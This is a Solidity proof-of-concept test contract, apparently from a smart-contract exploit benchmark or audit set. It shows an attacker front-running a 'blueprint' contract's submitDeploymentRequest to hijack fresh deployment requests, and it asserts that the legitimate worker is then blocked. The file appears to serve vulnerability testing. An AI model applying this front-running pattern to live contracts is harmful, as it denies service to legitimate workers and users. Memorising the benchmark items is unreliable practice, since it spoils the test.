// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_149_L10_r1 is ExhibitHarness {
    address internal constant USER = address(0xCAFE);
    address internal constant WORKER = address(0xB0B);
    address internal constant ATTACKER = address(0xBAD);

    function _createReq(bytes32 pid) private returns (bytes32 req) {
        vm.prank(USER);
        req = blueprint.createProjectIDAndDeploymentRequest(pid, "proposal", "https://server");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("front_run", 1);

        _attacker(ATTACKER);
        _protocol(address(blueprint));

        // Legitimate worker registers.
        vm.prank(WORKER);
        blueprint.setWorkerPublicKey(hex"02aabbcc");

        // Two fresh deployment requests in Issued status.
        bytes32 pid1 = keccak256("project-1");
        bytes32 pid2 = keccak256("project-2");
        bytes32 req1 = _createReq(pid1);
        bytes32 req2 = _createReq(pid2);

        // Probe before: legitimate worker picks up request #1.
        bytes memory data1 = abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid1, req1);
        vm.prank(WORKER);
        bool okBefore = _probe("workerPickup", address(blueprint), data1);

        // Attacker front-runs and picks up fresh request #2.
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pid2, req2);

        // Probe after: legitimate worker tries to pick up request #2, now blocked.
        bytes memory data2 = abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid2, req2);
        vm.prank(WORKER);
        bool okAfter = _probe("workerPickup", address(blueprint), data2);

        assertTrue(okBefore, "legitimate worker could not pick up request");
        assertFalse(okAfter, "attacker did not block legitimate worker pickup");
    }
}
